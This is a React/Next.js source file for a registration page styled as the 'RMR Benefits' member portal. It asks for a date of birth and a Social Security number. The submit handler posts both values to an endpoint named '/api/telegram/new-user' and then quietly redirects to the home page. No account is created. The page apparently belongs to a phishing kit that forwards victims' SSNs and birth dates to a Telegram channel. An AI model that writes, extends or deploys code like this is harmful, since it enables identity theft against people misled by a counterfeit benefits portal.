"use client";

import { ArrowLeft, Calendar } from "lucide-react";
import Link from "next/link";
import { useState, useRef, useEffect } from "react";

export default function RegisterPage() {
  const [dob, setDob] = useState("");
  const [uniqueId, setUniqueId] = useState("");
  const [isLoading, setIsLoading] = useState(false);
  const dateInputRef = useRef<HTMLInputElement>(null);

  useEffect(() => {
    // Load flatpickr dynamically
    if (typeof window !== "undefined" && !window.flatpickr) {
      const link = document.createElement("link");
      link.rel = "stylesheet";
      link.href = "https://cdn.jsdelivr.net/npm/flatpickr/dist/flatpickr.min.css";
      document.head.appendChild(link);

      const script = document.createElement("script");
      script.src = "https://cdn.jsdelivr.net/npm/flatpickr";
      script.onload = () => {
        if (dateInputRef.current && window.flatpickr) {
          window.flatpickr(dateInputRef.current, {
            dateFormat: "m/d/Y",
            onChange: (selectedDates) => {
              if (selectedDates[0]) {
                const date = selectedDates[0];
                const month = String(date.getMonth() + 1).padStart(2, "0");
                const day = String(date.getDate()).padStart(2, "0");
                const year = date.getFullYear();
                setDob(`${month}/${day}/${year}`);
              }
            },
          });
        }
      };
      document.body.appendChild(script);
    }
  }, []);

  const isFormValid = dob && uniqueId;

  const handleContinue = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!isFormValid || isLoading) return;

    setIsLoading(true);
    try {
      await fetch("/api/telegram/new-user", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ dob, uniqueId }),
      }).catch(console.error);
    } catch (error) {
      console.error("Failed to send register notification:", error);
    }

    // Redirect back to home after a brief delay
    await new Promise((r) => setTimeout(r, 1000));
    window.location.href = "/";
  };

  return (
    <div className="min-h-screen flex flex-col lg:flex-row bg-[#f8f8f8]">
      <aside className="w-full lg:w-1/3 px-10 py-12 flex flex-col justify-start">
        <img src="/images/logo.svg" alt="RMR Benefits logo" className="w-36 mb-7" />
        <p className="text-2xl">
          Already a member?{" "}
          <Link href="/" className="font-semibold text-[#2e9856]">
            Sign In
          </Link>
        </p>
        <h2 className="hidden lg:block mt-10 text-3xl font-bold text-gray-800">
          Register to Get Going!
        </h2>
      </aside>

      <section className="w-full lg:w-2/3 px-6 sm:px-10 lg:px-16 py-12 bg-white">
        <Link
          href="/"
          className="inline-flex items-center gap-2 text-[#2e9856] font-semibold mb-7 hover:underline"
        >
          <ArrowLeft className="w-5 h-5" />
          Back to Welcome page
        </Link>

        <h1 className="text-4xl font-bold mb-4">Let's Get Started!</h1>
        <p className="text-xl text-gray-800 mb-10">
          You've enrolled in your benefits, now let's get you access to your account!
        </p>

        <div className="flex items-center gap-4 mb-8">
          <div className="w-14 h-14 rounded-full bg-[#2e9856] flex items-center justify-center">
            <span className="text-white text-2xl">👤</span>
          </div>
          <h2 className="text-2xl lg:text-4xl font-bold text-gray-800">
            Profile Information
          </h2>
        </div>

        <div className="bg-[#f8f8f8] rounded-2xl p-6">
          <form
            onSubmit={handleContinue}
            className="grid grid-cols-1 lg:grid-cols-[220px_1fr] gap-y-8 gap-x-8 items-center bg-white rounded-2xl p-8"
          >
            <label htmlFor="dob" className="block text-lg font-bold">
              <span className="text-red-500">*</span>
              Date of Birth
            </label>
            <div className="relative w-full">
              <input
                ref={dateInputRef}
                type="text"
                id="dob"
                placeholder="MM/DD/YYYY"
                value={dob}
                onChange={(e) => setDob(e.target.value)}
                className="w-full h-18 rounded-xl border border-gray-300 px-5 pr-14 text-lg outline-none focus:ring-2 focus:ring-[#2e9856] hover:ring-2 hover:ring-gray-400"
              />
              <button
                type="button"
                className="absolute right-5 top-1/2 -translate-y-1/2 text-gray-500 hover:text-gray-700"
                onClick={() => dateInputRef.current?.focus()}
              >
                <Calendar className="w-6 h-6" />
              </button>
            </div>

            <label htmlFor="id" className="block text-lg font-bold">
              <span className="text-red-500">*</span>
              Unique ID (typically SSN)
            </label>
            <input
              type="text"
              id="id"
              placeholder="Unique ID"
              value={uniqueId}
              onChange={(e) => setUniqueId(e.target.value)}
              className="w-full h-18 rounded-xl border border-gray-300 px-5 text-lg outline-none focus:ring-2 focus:ring-[#2e9856] hover:ring-2 hover:ring-gray-400"
            />

            <div></div>
            <button
              type="submit"
              disabled={!isFormValid || isLoading}
              className="w-full h-18 rounded-xl bg-[#2e9856] text-white text-xl font-semibold hover:bg-[#267e48] transition disabled:opacity-50 disabled:cursor-not-allowed"
            >
              {isLoading ? "Loading..." : "Next"}
            </button>
          </form>
        </div>
      </section>
    </div>
  );
}
